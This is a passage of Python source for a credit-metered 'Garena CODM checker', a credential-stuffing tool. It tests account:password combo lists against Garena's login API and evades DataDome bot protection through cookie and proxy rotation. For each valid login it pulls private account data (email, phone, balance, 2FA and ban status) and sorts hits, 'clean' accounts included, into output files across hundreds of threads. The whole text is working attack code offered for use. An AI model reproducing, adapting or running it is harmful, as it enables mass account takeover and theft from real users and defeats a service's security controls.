        if _403_CONSEC[0] >= RUN_WIDE_403_CAP:
            _403_BREAK[0] = True
            return True
        return _403_BREAK[0]


def _note_success() -> None:
    with _403_LOCK:
        _403_CONSEC[0] = 0


def run_aborted() -> bool:
    with _403_LOCK:
        return _403_BREAK[0]


# ── hash + prelogin + login (verbatim from codm.py) ────────────────────
def hash_password(password: str, v1: str, v2: str) -> str:
    md5 = hashlib.md5(urllib.parse.unquote(password).encode('utf-8')).hexdigest()
    inner = hashlib.sha256((md5 + v1).encode()).hexdigest()
    outer = hashlib.sha256((inner + v2).encode()).hexdigest()
    key = bytes.fromhex(outer)
    pt = bytes.fromhex(md5)
    return AES.new(key, AES.MODE_ECB).encrypt(pt).hex()[:32]


_CAPTCHA_MARKERS = (b'<html', b'<!doctype', b'datadome', b'interstitial',
                    b'captcha', b'robot', b'blocked')


def _is_fake(r) -> bool:
    if 'text/html' in r.headers.get('content-type', '').lower():
        return True
    low = r.content[:200].lower()
    return any(m in low for m in _CAPTCHA_MARKERS)


def prelogin(session, account, cm: CookieManager,
             dd_mgr: DataDomeManager, pm: ProxyManager,
             retries: int = INNER_RETRIES):
    url = 'https://sso.garena.com/api/prelogin'
    all_403 = True
    saw_network = False
    cosmetic_flips = 0

    for attempt in range(retries):
        if run_aborted():
            return 'IP_DEAD', None

        _rate_limit()

        params = {'app_id': APP_ID, 'account': account,
                  'format': 'json', 'id': str(int(time.time() * 1000))}
        try:
            ck = session.cookies.get_dict()
            cookie_header = '; '.join(
                f'{k}={ck[k]}' for k in ('apple_state_key', 'datadome', 'sso_key',
                                         '_ga', '_ga_XB5PSHEQB4', '_ga_1M7M9L6VPX')
                if k in ck
            )
            headers = {
                'Host': 'sso.garena.com',
                'Connection': 'keep-alive',
                'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
                'Accept': 'application/json, text/plain, */*',
                'sec-ch-ua-mobile': '?1',
                'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
                              '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
                'sec-ch-ua-platform': '"Android"',
                'Sec-Fetch-Site': 'same-origin',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Dest': 'empty',
                'Referer': 'https://sso.garena.com/universal/login?app_id=10100&redirect_uri=https%3A%2F%2Faccount.garena.com%2F&locale=en-PH',
                'Accept-Encoding': 'gzip, deflate, br',
                'Accept-Language': 'en-PH,en-US;q=0.9,en;q=0.8',
            }
            if cookie_header:
                headers['cookie'] = cookie_header
            timeout = 8 if pm and pm.loaded() else 5
            r = session.get(url, headers=headers, params=params, timeout=timeout)

            if r.status_code == 403:
                all_403 = True
                if _note_403():
                    return 'IP_DEAD', None
                cur_dd = session.cookies.get('datadome') or dd_mgr.get_datadome()

                pick = cm.pick(exclude=cur_dd)
                if pick:
                    if cur_dd:
                        cm.report_soft_fail(cur_dd)
                    applyck(session, pick)
                    v = extract_dd(pick)
                    if v:
                        dd_mgr.set_datadome(v)
                        set_dd(session, v)
                    if attempt < retries - 1:
                        continue

                fresh = fetch_dd(session)
                if fresh:
                    if cur_dd:
                        cm.report_soft_fail(cur_dd)
                    set_dd(session, fresh)
                    dd_mgr.set_datadome(fresh)
                    if attempt < retries - 1:
                        continue

                if pm and pm.loaded():
                    pm.report_failure(_current_proxy(session))
                    session.proxies.clear()
                    nxt = pm.next()
                    if nxt:
                        session.proxies.update(nxt)
                    if attempt < retries - 1:
                        continue

                status = dd_mgr.handle_403()
                if status == 'retry':
                    if attempt < retries - 1:
                        continue
                elif status == 'ip_changed':
                    fresh = fetch_dd(session)
                    if fresh:
                        set_dd(session, fresh)
                        dd_mgr.set_datadome(fresh)
                    if attempt < retries - 1:
                        continue
                elif status == 'ip_cosmetic':
                    cosmetic_flips += 1
                    if cosmetic_flips >= IP_DEAD_THRESHOLD:
                        return 'IP_DEAD', None
                    if attempt < retries - 1:
                        continue
                elif status in ('ip_timeout', 'ip_unknown'):
                    return 'IP_BLOCKED', None

                if attempt < retries - 1:
                    continue
                all_403 = True
                break

            if r.status_code == 429:
                all_403 = False
                time.sleep(0.5)
                continue

            r.raise_for_status()

            if _is_fake(r):
                bad = session.cookies.get('datadome') or dd_mgr.get_datadome()
                if bad:
                    cm.ban(bad)
                    dd_mgr.clear_datadome()
                pick = cm.pick(exclude=bad)
                if pick:
                    applyck(session, pick)
                    v = extract_dd(pick)
                    if v:
                        dd_mgr.set_datadome(v)
                        set_dd(session, v)
                else:
                    fresh = fetch_dd(session)
                    if fresh:
                        set_dd(session, fresh)
                        dd_mgr.set_datadome(fresh)
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            try:
                data = r.json()
            except json.JSONDecodeError:
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            new_dd = r.cookies.get('datadome')
            if new_dd:
                dd_mgr.set_datadome(new_dd)

            if 'error' in data:
                err = data['error']
                if err == 'error_no_account':
                    _note_success()
                    return 'NO_ACCOUNT', None
                if err in ('error_auth', 'error_user_ban', 'error_security_ban'):
                    _note_success()
                    return 'ERROR_AUTH', err
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            v1, v2 = data.get('v1'), data.get('v2')
            if not v1 or not v2:
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            _note_success()
            dd_mgr.reset_403()
            return v1, v2

        except (requests.ConnectionError, requests.Timeout,
                requests.exceptions.ProxyError, requests.exceptions.SSLError):
            all_403 = False
            saw_network = True
            if pm and pm.loaded():
                pm.report_failure(_current_proxy(session))
                session.proxies.clear()
                nxt = pm.next()
                if nxt:
                    session.proxies.update(nxt)
            if attempt < retries - 1:
                time.sleep(min(2 ** attempt, 8) + random.uniform(0, 1))
                continue
        except Exception:
            all_403 = False
            if attempt < retries - 1:
                continue

    if all_403:
        return 'IP_BLOCKED', None
    if saw_network:
        return 'NETWORK_ERROR', None
    return None, None


def login(session, account: str, password: str, v1: str, v2: str):
    hashed = hash_password(password, v1, v2)
    url = 'https://sso.garena.com/api/login'
    params = {'app_id': APP_ID, 'account': account, 'password': hashed,
              'redirect_uri': 'https://account.garena.com/',
              'format': 'json', 'id': str(int(time.time() * 1000))}
    ck = session.cookies.get_dict()
    cookie_header = '; '.join(
        f'{k}={ck[k]}' for k in ('apple_state_key', 'datadome', 'sso_key') if k in ck
    )
    headers = {
        'accept': 'application/json, text/plain, */*',
        'referer': 'https://account.garena.com/',
        'user-agent': MSDK_UA,
        'sec-ch-ua': MSDK_SEC_CH_UA,
        'sec-ch-ua-platform': '"Android"',
        'sec-ch-ua-mobile': '?1',
        'X-Requested-With': 'com.garena.game.codm',
    }
    if cookie_header:
        headers['cookie'] = cookie_header
    try:
        r = session.get(url, headers=headers, params=params, timeout=8)
        r.raise_for_status()
    except requests.RequestException:
        return None
    try:
        data = r.json()
    except json.JSONDecodeError:
        return None
    if 'error' in data:
        err = data['error']
        if err in ('ACCOUNT DOESNT EXIST', 'error_no_account', 'error_auth',
                   'error_user_ban', 'error_security_ban'):
            return f'permanent_fail:{err}'
        return None
    sk = data.get('session_key') or data.get('sessionKey')
    if sk:
        session.cookies.set('session_key', sk, domain='.garena.com')
    return (r.cookies.get('sso_key')
            or r.cookies.get('session_key')
            or data.get('sso_key')
            or sk
            or '_ok_')


# ── full-info verify (multi-endpoint) ──────────────────────────────────
def _api_get(session, url: str) -> Optional[Any]:
    ck = session.cookies.get_dict()
    cookie_header = '; '.join(
        f'{k}={ck[k]}' for k in ('apple_state_key', 'datadome', 'sso_key', 'session_key')
        if k in ck
    )
    headers = {
        'accept': 'application/json, text/plain, */*',
        'referer': 'https://account.garena.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                      'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36',
        'X-Requested-With': 'XMLHttpRequest',
    }
    if cookie_header:
        headers['cookie'] = cookie_header
    try:
        r = session.get(url, headers=headers, timeout=8)
        if r.status_code != 200:
            return None
        return r.json()
    except Exception:
        return None


def _mask_email(email: str) -> str:
    if not email or '@' not in email:
        return email or '—'
    local, _, domain = email.partition('@')
    if len(local) <= 2:
        return f'{local[0]}***@{domain}'
    return f'{local[0]}{"*" * (len(local) - 2)}{local[-1]}@{domain}'


def _mask_phone(phone: str) -> str:
    digits = re.sub(r'\D', '', phone or '')
    if len(digits) < 6:
        return phone or '—'
    return f'+{digits[:-6]}{"*" * 4}{digits[-2:]}'


def verify_full(session) -> Tuple[Optional[dict], str]:
    init = _api_get(session, 'https://account.garena.com/api/account/init')
    if not isinstance(init, dict):
        return None, 'verify_network'
    if 'error_auth' in init:
        return None, 'wrong_password'
    if 'error' in init:
        return None, str(init['error'])
    if 'user_info' not in init:
        return None, 'verify_unknown'

    info: Dict[str, Any] = {
        'uid': None, 'username': None, 'country': None,
        'email': None, 'mobile': None, 'shell': 0,
        'banned': False, 'has_email': False, 'has_mobile': False, 'has_2fa': False,
        'has_codm': False,
        'codm_uid': None, 'codm_nickname': None, 'codm_level': 0, 'codm_region': None,
        'is_clean': False,
    }

    ui = init.get('user_info') or {}
    info['uid'] = str(ui.get('uid') or ui.get('user_id') or '') or None
    info['username'] = ui.get('username') or ui.get('nickname')

    acc = _api_get(session, 'https://account.garena.com/api/account/get')
    if isinstance(acc, dict):
        if 'data' in acc and isinstance(acc['data'], dict):
            acc = acc['data']
        info['country'] = acc.get('country') or acc.get('country_code')
        info['email'] = acc.get('email')
        info['mobile'] = acc.get('mobile') or acc.get('phone')
        try:
            info['shell'] = int(
                acc.get('shell') or acc.get('shell_balance') or acc.get('garena_shell') or 0
            )
        except (TypeError, ValueError):
            info['shell'] = 0

    games = _api_get(session, 'https://account.garena.com/api/account/get_game_bind_list')
    game_list: List[Any] = []
    if isinstance(games, dict):
        game_list = (
            games.get('game_list') or games.get('games')
            or games.get('data') or games.get('list') or []
        )
    elif isinstance(games, list):
        game_list = games

    for g in game_list:
        if not isinstance(g, dict):
            continue
        name = str(g.get('game_name') or g.get('name') or '').upper()
        app_id = str(g.get('app_id') or g.get('appid') or g.get('id') or '')
        if 'CODM' in name or 'CALL OF DUTY' in name or app_id == '10100':
            info['has_codm'] = True
            info['codm_uid'] = str(
                g.get('uid') or g.get('role_uid') or g.get('game_uid') or ''
            ) or None
            info['codm_nickname'] = g.get('nickname') or g.get('role_name') or g.get('ign')
            try:
                info['codm_level'] = int(g.get('level') or g.get('role_level') or 0)
            except (TypeError, ValueError):
                info['codm_level'] = 0
            info['codm_region'] = g.get('region') or g.get('server') or info['country']
            break

    sec = _api_get(session, 'https://account.garena.com/api/account/get_security_status')
    if isinstance(sec, dict):
        info['banned'] = bool(sec.get('is_banned') or sec.get('banned'))
        info['has_email'] = bool(sec.get('email_bound') or sec.get('has_email'))
        info['has_mobile'] = bool(sec.get('mobile_bound') or sec.get('has_mobile'))
        info['has_2fa'] = bool(sec.get('has_2fa') or sec.get('twofa_enabled'))
        info['is_clean'] = (not info['banned']) and (
            info['has_email'] or info['has_mobile'] or info['has_2fa']
        )
    else:
        info['is_clean'] = info['has_codm'] and bool(info['email'] or info['mobile'])

    return info, ''


# ── per-thread session ─────────────────────────────────────────────────
_tl = threading.local()


def _make_session() -> requests.Session:
    s = requests.Session()
    retry = Retry(total=1, connect=1, read=0, status=0,
                  backoff_factor=0.3, allowed_methods=['GET', 'POST'])
    ad = requests.adapters.HTTPAdapter(pool_connections=64, pool_maxsize=64,
                                       max_retries=retry, pool_block=True)
    s.mount('http://', ad)
    s.mount('https://', ad)
    return s


def _thread_session(pm: ProxyManager) -> requests.Session:
    s = getattr(_tl, 'session', None)
    if s is None:
        s = _make_session()
        if pm.loaded():
            nxt = pm.next()
            if nxt:
                s.proxies.update(nxt)
        _tl.session = s
    return s


def _reset_for_account(session, cm: CookieManager,
                       dd_mgr: DataDomeManager, rotate_always: bool) -> None:
    session.cookies.clear()
    init_ga(session)
    dd_mgr.clear_session_datadome(session)

    if not rotate_always:
        cur = dd_mgr.get_datadome()
        if cur:
            set_dd(session, cur)
            return

    seed = cm.pick_fresh(exclude=dd_mgr.get_datadome())
    if seed:
        applyck(session, seed)
        v = extract_dd(seed)
        if v:
            dd_mgr.set_datadome(v)
            set_dd(session, v)
        return

    fresh = fetch_dd(session)
    if fresh:
        dd_mgr.set_datadome(fresh)
        set_dd(session, fresh)


# ── single check (full info) ───────────────────────────────────────────
def check_one_full(account: str, password: str,
                   cm: CookieManager, pm: ProxyManager,
                   rotate_always: bool) -> Tuple[str, str, Optional[dict]]:
    """Returns (status, reason, info). status: 'valid' | 'invalid' | 'error'."""
    dd_mgr = DataDomeManager()
    s = _thread_session(pm)
    last_reason = 'exhausted'
    used = 0
    while used < OUTER_RETRIES:
        if run_aborted():
            return 'error', 'run_aborted', None
        used += 1

        _reset_for_account(s, cm, dd_mgr, rotate_always)

        v1, v2 = prelogin(s, account, cm, dd_mgr, pm)

        if v1 == 'IP_DEAD':
            return 'error', 'ip_dead', None
        if v1 == 'IP_BLOCKED':
            last_reason = 'ip_blocked'
            time.sleep(min(2 ** used, 6) + used * 0.5)
            continue
        if v1 == 'NETWORK_ERROR':
            last_reason = 'prelogin_network'
            time.sleep(min(2 ** used, 6))
            continue
        if v1 == 'NO_ACCOUNT':
            return 'invalid', "Account Doesn't Exist", None
        if v1 == 'ERROR_AUTH':
            return 'invalid', str(v2) if v2 else 'auth_failed', None
        if not v1 or not v2:
            last_reason = 'prelogin_soft_fail'
            time.sleep(0.5)
            continue

        try:
            sso = login(s, account, password, v1, v2)
        except (requests.ConnectionError, requests.Timeout):
            last_reason = 'login_network'
            time.sleep(min(2 ** used, 6))
            continue
        except requests.RequestException as e:
            last_reason = f'login_{type(e).__name__}'
            continue

        if isinstance(sso, str) and sso.startswith('permanent_fail:'):
            return 'invalid', sso.split(':', 1)[1], None
        if not sso:
            return 'invalid', 'wrong_password', None

        info, reason = verify_full(s)
        if info is None:
            if reason in ('wrong_password', 'error_auth'):
                return 'invalid', reason, None
            last_reason = reason or 'verify_soft_fail'
            time.sleep(0.3)
            continue

        d = s.cookies.get('datadome')
        if d:
            cm.harvest(d)
        return 'valid', '', info

    return 'error', last_reason, None


# ── formatting ─────────────────────────────────────────────────────────
def fmt_valid(account: str, info: dict) -> str:
    lines = [f'{B}{G}✔ VALID{X}']
    lines.append(f'  ┌ account: {B}{account}{X}')
    lines.append(f'  ├ uid:     {info.get("uid") or "—"}')
    lines.append(f'  ├ username:{info.get("username") or "—"}')
    lines.append(f'  ├ country: {info.get("country") or "—"}')
    lines.append(f'  ├ shell:   {int(info.get("shell") or 0):,}')
    lines.append(f'  ├ email:   {_mask_email(info.get("email") or "")}')
    lines.append(f'  ├ mobile:  {_mask_phone(info.get("mobile") or "")}')
    if info.get('banned'):
        lines.append(f'  ├ status:  {R}BANNED{X}')
    elif info.get('is_clean'):
        lines.append(f'  ├ status:  {G}CLEAN{X}')
    else:
        lines.append(f'  ├ status:  {Y}NOT CLEAN{X}')
    if info.get('has_codm'):
        lines.append(f'  ├──── CODM ────')
        lines.append(f'  ├ level:   {info.get("codm_level") or 0}')
        lines.append(f'  ├ ign:     {info.get("codm_nickname") or "—"}')
        lines.append(f'  ├ uid:     {info.get("codm_uid") or "—"}')
        lines.append(f'  └ region:  {info.get("codm_region") or "—"}')
    else:
        lines.append(f'  └ codm:    {R}not linked{X}')
    return '\n'.join(lines)


def fmt_invalid(account: str, reason: str) -> str:
    return (
        f'{B}{R}✖ INVALID{X}\n'
        f'  ┌ account: {account}\n'
        f'  └ reason:  {reason}'
    )


def fmt_error(account: str, reason: str) -> str:
    return (
        f'{B}{Y}⚠ ERROR{X}\n'
        f'  ┌ account: {account}\n'
        f'  └ reason:  {reason}'
    )


# ── credits gate ───────────────────────────────────────────────────────
def ensure_credits(user: str, needed: int) -> bool:
    if is_admin(user):
        return True
    if needed <= 0:
        return True
    if db_take_credits(user, needed):
        return True
    have = db_credits(user)
    print(f'{R}✖ insufficient credits — need {needed:,}, have {have:,}{X}')
    return False


# ── CLI: single check ──────────────────────────────────────────────────
def cmd_check(combo: str, cm: CookieManager, pm: ProxyManager) -> None:
    parsed = _clean_line(combo)
    if not parsed:
        print(f'{R}✖ invalid combo (expected user:pass){X}')
        return
    account, password = parsed
    user = _current_user()
    db_ensure_user(user)
    if not ensure_credits(user, CREDITS_PER_CHECK):
        return

    print(f'{D}▸ checking {account}…{X}')
    t0 = time.time()
    res, reason, info = check_one_full(
        account, password, cm, pm, rotate_always=False,
    )
    db_log_check(user, account, res == 'valid', info if res == 'valid' else None)

    if res == 'valid' and info:
        print(fmt_valid(account, info))
    elif res == 'invalid':
        print(fmt_invalid(account, reason))
    else:
        print(fmt_error(account, reason))
    print(f'{D}  ({time.time() - t0:.1f}s){X}')


# ── CLI: bulk check ────────────────────────────────────────────────────
def cmd_bulk(file_path: str, threads: int,
             cm: CookieManager, pm: ProxyManager) -> None:
    user = _current_user()
    db_ensure_user(user)
    accounts = parse_accounts(Path(file_path))
    if not accounts:
        print(f'{R}✖ no valid account:password lines in {file_path}{X}')
        return

    cost = 0 if is_admin(user) else len(accounts) * CREDITS_PER_CHECK
    if cost > 0 and not ensure_credits(user, cost):
        return

    ts = datetime.now().strftime('%Y%m%d_%H%M%S')
    out = Path('Results') / f'{Path(file_path).stem}_{ts}'
    out.mkdir(parents=True, exist_ok=True)

    v_f = open(out / 'valid.txt', 'w', encoding='utf-8', buffering=1)
    v_codm = open(out / 'valid_codm.txt', 'w', encoding='utf-8', buffering=1)
    v_clean = open(out / 'valid_clean.txt', 'w', encoding='utf-8', buffering=1)
    v_det = open(out / 'valid_detailed.txt', 'w', encoding='utf-8', buffering=1)
    i_f = open(out / 'invalid.txt', 'w', encoding='utf-8', buffering=1)
    e_f = open(out / 'errors.txt', 'w', encoding='utf-8', buffering=1)

    rotate_always = cm.size() >= 20
    lock = threading.Lock()
    counts = {'valid': 0, 'invalid': 0, 'error': 0, 'done': 0,
              'codm': 0, 'clean': 0, 'shell_top': 0, 'level_top': 0}
    hist: Dict[str, int] = {}
    total = len(accounts)
    start = time.time()
    stop = threading.Event()

    def _stats():
        d = counts['done']
        el = max(time.time() - start, 0.001)
        rate = d / el
        eta = (total - d) / rate if rate > 0 else 0
        sys.stdout.write(
            f'\r  {D}[{d}/{total}] '
            f'{G}valid={counts["valid"]}{X} {D}|{X} '
            f'{R}inv={counts["invalid"]}{X} {D}|{X} '
            f'{Y}err={counts["error"]}{X} {D}|{X} '
            f'{M}codm={counts["codm"]}{X} {D}|{X} '
            f'{C}clean={counts["clean"]}{X} {D}|{X} '
            f'{rate:.1f}/s  eta={int(eta // 60)}m{int(eta % 60):02d}s   '
        )
        sys.stdout.flush()

    def handle(account: str, password: str) -> None:
        if stop.is_set():
            return
        try:
            res, reason, info = check_one_full(
                account, password, cm, pm, rotate_always,
            )
        except Exception as e:
            res, reason, info = 'error', f'exc_{type(e).__name__}', None

        if reason in ('ip_dead', 'run_aborted'):
            stop.set()

        db_log_check(user, account, res == 'valid', info if res == 'valid' else None)

        with lock:
            counts['done'] += 1
            counts[res] += 1
            hist[reason] = hist.get(reason, 0) + 1
            if res == 'valid' and info:
                v_f.write(f'{account}:{password}\n')
                v_det.write(f'=== {account}:{password} ===\n')
                v_det.write(json.dumps(info, default=str) + '\n\n')
                if info.get('has_codm'):
                    counts['codm'] += 1
                    v_codm.write(f'{account}:{password}\n')
                    if info.get('is_clean'):
                        counts['clean'] += 1
                        v_clean.write(f'{account}:{password}\n')
                lvl = int(info.get('codm_level') or 0)
                if lvl > counts['level_top']:
                    counts['level_top'] = lvl
                sh = int(info.get('shell') or 0)
                if sh > counts['shell_top']:
                    counts['shell_top'] = sh
                tag = f'{G}✔ VALID  {X}'
            elif res == 'invalid':
                i_f.write(f'{account}:{password}\n')
                tag = f'{R}✖ INVALID{X}'
            else:
                e_f.write(f'{account}:{password}  | {reason}\n')
                tag = f'{Y}⚠ ERROR  {X}'
            sys.stdout.write(f'\r\033[K  {tag}  {account}:{password}  {D}({reason}){X}\n')
            sys.stdout.flush()
            if counts['done'] % 5 == 0 or counts['done'] == total:
                _stats(); sys.stdout.write('\n'); sys.stdout.flush()

    print(f'  {C}▶ Running {total} accounts on {threads} threads{X}')
    print(f'  {D}  pool={cm.size()}  proxies={pm.size()}  '
          f'rotate_per_account={rotate_always}{X}')
    print(f'  {D}  Output: {out}{X}\n')

    in_flight = max(threads * IN_FLIGHT_MULT, 1)
    aborted = False
    try:
        with ThreadPoolExecutor(max_workers=threads) as ex:
            pending = set()
            it = iter(accounts)
            for _ in range(min(in_flight, total)):
                try:
                    a, p = next(it)
                except StopIteration:
                    break
                pending.add(ex.submit(handle, a, p))
            while pending:
                if stop.is_set() or run_aborted():
                    aborted = True
                    break
                done, pending = wait(pending, return_when=FIRST_COMPLETED, timeout=0.2)
                for f in done:
                    try:
                        f.result()
                    except Exception:
                        pass
                while len(pending) < in_flight and not stop.is_set():
                    try:
                        a, p = next(it)
                    except StopIteration:
                        break
                    pending.add(ex.submit(handle, a, p))
    except KeyboardInterrupt:
        stop.set()
        print(f'\n  {Y}⚠ Interrupted — flushing{X}')
    finally:
        for f in (v_f, v_codm, v_clean, v_det, i_f, e_f):
            f.close()

    elapsed = max(time.time() - start, 0.001)
    rate = counts['done'] / elapsed
    print()
    print(f'  {B}{G}✔ Valid:    {counts["valid"]}{X}')
    print(f'  {B}{R}✖ Invalid:  {counts["invalid"]}{X}')
    print(f'  {B}{Y}⚠ Errors:   {counts["error"]}{X}')
    print(f'  {B}{M}◈ CODM:     {counts["codm"]}{X}')
    print(f'  {B}{C}✨ Clean:    {counts["clean"]}{X}')
    print(f'  {B}▲ Top lvl:  {counts["level_top"]}{X}')
    print(f'  {B}◆ Top shell:{counts["shell_top"]:,}{X}')
    print(f'  {D}Processed: {counts["done"]}/{total}  ·  {rate:.2f}/s  ·  '
          f'{int(elapsed // 60)}m{int(elapsed % 60):02d}s{X}')
    print(f'  {C}Saved: {out}{X}\n')

    if hist:
        print(f'  {D}reason histogram:{X}')
        for reason, n in sorted(hist.items(), key=lambda kv: -kv[1]):
            print(f'    {D}{reason:<26}{X} {n}')
        print()

    if aborted:
        print(f'  {B}{R}⚠ RUN ABORTED — IP range appears dead.{X}')
        print(f'  {Y}  Switch VPN/proxies or use residential/home IP.{X}\n')


# ── CLI: credits / admin ───────────────────────────────────────────────
def cmd_gen(credits: int, count: int) -> None:
    user = _current_user()
    db_ensure_user(user)
    if not is_admin(user):
        print(f'{R}✖ admin only{X}')
        return
    if credits <= 0 or count <= 0:
        print(f'{R}✖ credits and count must be > 0{X}')
        return
    credits = min(credits, 1_000_000)
    count = min(count, 200)
    keys = []
    for _ in range(count):
        k = gen_key()
        db_create_key(k, credits, user)
        keys.append(k)
    ts = datetime.now().strftime('%Y%m%d_%H%M%S')
    out = Path('Keys') / f'keys_{ts}.txt'
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text('\n'.join(keys) + '\n', encoding='utf-8')
    print(f'{G}✔ generated {count} × {credits:,} credits{X}')
    print(f'{D}  {out}{X}')
    for k in keys[:10]:
        print(f'    {k}')
    if len(keys) > 10:
        print(f'    {D}… +{len(keys) - 10} more in file{X}')


def cmd_redeem(key: str) -> None:
    user = _current_user()
    db_ensure_user(user)
    got = db_redeem_key(key, user)
    if got is None:
        print(f'{R}✖ invalid, revoked, or already used{X}')
        return
    print(f'{G}✔ redeemed {got:,} credits{X}')
    print(f'{D}  balance: {db_credits(user):,}{X}')


def cmd_me() -> None:
    user = _current_user()
    row = db_ensure_user(user)
    st = db_user_stats(user)
    tag = ' ★admin' if is_admin(user) else ''
    print(f'{B}{C}◈ {user}{tag}{X}')
    print(f'  credits:  {B}{int(row["credits"]):,}{X}')
    print(f'  checks:   {st["total"]:,}')
    print(f'  valid:    {st["ok"]:,}')
    print(f'  codm:     {st["codm"]:,}')
    print(f'  clean:    {st["clean"]:,}')
    print(f'  top lvl:  {st["max_lv"]}')
    print(f'  cost/chk: {CREDITS_PER_CHECK} (free for admins)')


def cmd_users() -> None:
    user = _current_user()
    if not is_admin(user):
        print(f'{R}✖ admin only{X}')
        return
    rows = db_all_users()
    if not rows:
        print(f'{D}no users yet{X}')
        return
    print(f'{B}{C}◈ USERS{X}')
    for r in rows:
        tag = '★' if r['is_admin'] else '·'
        print(f'  {tag} {r["user_id"]:<24} {int(r["credits"]):>10,}')


def cmd_stats() -> None:
    user = _current_user()
    if not is_admin(user):
        print(f'{R}✖ admin only{X}')
        return
    s = db_global_stats()
    print(f'{B}{C}◈ GLOBAL STATS{X}')
    print(f'  users:         {s["users"]:,}')
    print(f'  checks:        {s["total_checks"]:,}  (24h: {s["checks_24h"]:,})')
    print(f'  codm hits:     {s["codm"]:,}')
    print(f'  clean hits:    {s["clean"]:,}')
    print(f'  keys total:    {s["keys_total"]:,}')
    print(f'  keys live:     {s["keys_live"]:,}')
    print(f'  keys used:     {s["keys_used"]:,}')


# ── helpers ────────────────────────────────────────────────────────────
def _clean_line(line: str) -> Optional[Tuple[str, str]]:
    line = line.strip().lstrip('\ufeff\ufffe')
    if ':' not in line:
        return None
    a, p = line.split(':', 1)
    a, p = a.strip(), p.strip()
    if not a or not p:
        return None
    return a, p


def parse_accounts(path: Path) -> List[Tuple[str, str]]:
    lines = path.read_text(encoding='utf-8', errors='ignore').splitlines()
    return [t for line in lines if (t := _clean_line(line))]


# ── interactive menu ───────────────────────────────────────────────────
def interactive_menu(cm: CookieManager, pm: ProxyManager) -> None:
    user = _current_user()
    db_ensure_user(user)
    tag = ' ★admin' if is_admin(user) else ''
    while True:
        print()
        print(f'  {B}{C}◈ CODM CHECKER{X}   {D}user={user}{tag}  '
              f'credits={db_credits(user):,}  pool={cm.size()}  '
              f'proxies={pm.size()}{X}')
        print(f'  {D}─────────────────────────────────────────────{X}')
        print(f'  {B}[1]{X} Single check')
        print(f'  {B}[2]{X} Bulk check (from Combo/*.txt)')
        print(f'  {B}[3]{X} Redeem key')
        print(f'  {B}[4]{X} My stats')
        if is_admin(user):
            print(f'  {B}[5]{X} Generate keys   {D}(admin){X}')
            print(f'  {B}[6]{X} List users      {D}(admin){X}')
            print(f'  {B}[7]{X} Global stats    {D}(admin){X}')
        print(f'  {B}[0]{X} Exit')
        try:
            choice = input(f'  {C}❯ {X}').strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return
        if choice == '0':
            return
        elif choice == '1':
            combo = input(f'  {C}account:password ❯ {X}').strip()
            if combo:
                try:
                    cmd_check(combo, cm, pm)
                except Exception as e:
                    print(f'{R}error: {e}{X}')
        elif choice == '2':
            fp = _pick_combo_file()
            if fp is None:
                continue
            raw = input(f'  {C}Threads [default {DEFAULT_THREADS}]: {X}').strip()
            try:
                threads = max(1, min(int(raw) if raw else DEFAULT_THREADS, 500))
            except ValueError:
                threads = DEFAULT_THREADS
            try:
                cmd_bulk(str(fp), threads, cm, pm)
            except Exception as e:
                print(f'{R}error: {e}{X}')
        elif choice == '3':
            key = input(f'  {C}KEY ❯ {X}').strip()
            if key:
                cmd_redeem(key)
        elif choice == '4':
            cmd_me()
        elif choice == '5' and is_admin(user):
            raw = input(f'  {C}credits per key ❯ {X}').strip()
            cnt_raw = input(f'  {C}how many keys [1] ❯ {X}').strip() or '1'
            try:
                cmd_gen(int(raw), int(cnt_raw))
            except ValueError:
                print(f'{R}✖ numbers only{X}')
        elif choice == '6' and is_admin(user):
            cmd_users()
        elif choice == '7' and is_admin(user):
            cmd_stats()
        else:
            print(f'{R}unknown option{X}')


def _pick_combo_file() -> Optional[Path]:
    combo = Path('Combo')
    combo.mkdir(exist_ok=True)
    files = sorted(combo.glob('*.txt'))
    if not files:
        print(f'  {R}No .txt files in Combo/.{X}')
        return None
    for idx, fp in enumerate(files, 1):
        try:
            size = fp.stat().st_size
        except OSError:
            size = 0
        print(f'  [{idx}]  {fp.name}   {D}({size} B){X}')
    while True:
        raw = input(f'  {C}❯ File #: {X}').strip()
        try:
            n = int(raw)
            if 1 <= n <= len(files):
                return files[n - 1]
        except ValueError:
            pass
        print(f'  {R}Invalid.{X}')


# ── argparse entry ─────────────────────────────────────────────────────
def _cli_main(argv: List[str]) -> int:
    import argparse
    p = argparse.ArgumentParser(prog='checker', description='Garena CODM checker (credit-managed)')
    sub = p.add_subparsers(dest='cmd')

    sp = sub.add_parser('check', help='single check')
    sp.add_argument('combo', help='account:password')

    sp = sub.add_parser('bulk', help='bulk check')
    sp.add_argument('file', help='path to combos .txt')
    sp.add_argument('--threads', type=int, default=DEFAULT_THREADS)

    sp = sub.add_parser('gen', help='admin: generate keys')
    sp.add_argument('credits', type=int)
    sp.add_argument('count', type=int, nargs='?', default=1)

    sp = sub.add_parser('redeem', help='redeem a key')
    sp.add_argument('key')

    sub.add_parser('me', help='my stats')
    sub.add_parser('users', help='list users (admin)')
    sub.add_parser('stats', help='global stats (admin)')

    args = p.parse_args(argv)

    cm = CookieManager()
    pm = ProxyManager()
    user = _current_user()
    db_ensure_user(user)

    if args.cmd == 'check':
        cmd_check(args.combo, cm, pm)
    elif args.cmd == 'bulk':
        cmd_bulk(args.file, args.threads, cm, pm)
    elif args.cmd == 'gen':
        cmd_gen(args.credits, args.count)
    elif args.cmd == 'redeem':
        cmd_redeem(args.key)
    elif args.cmd == 'me':
        cmd_me()
    elif args.cmd == 'users':
        cmd_users()
    elif args.cmd == 'stats':
        cmd_stats()
    else:
        p.print_help()
        return 1
    return 0


def main() -> None:
    init_db()
    user = _current_user()
    db_ensure_user(user)

    if len(sys.argv) > 1:
        sys.exit(_cli_main(sys.argv[1:]))

    cm = CookieManager()
    pm = ProxyManager()

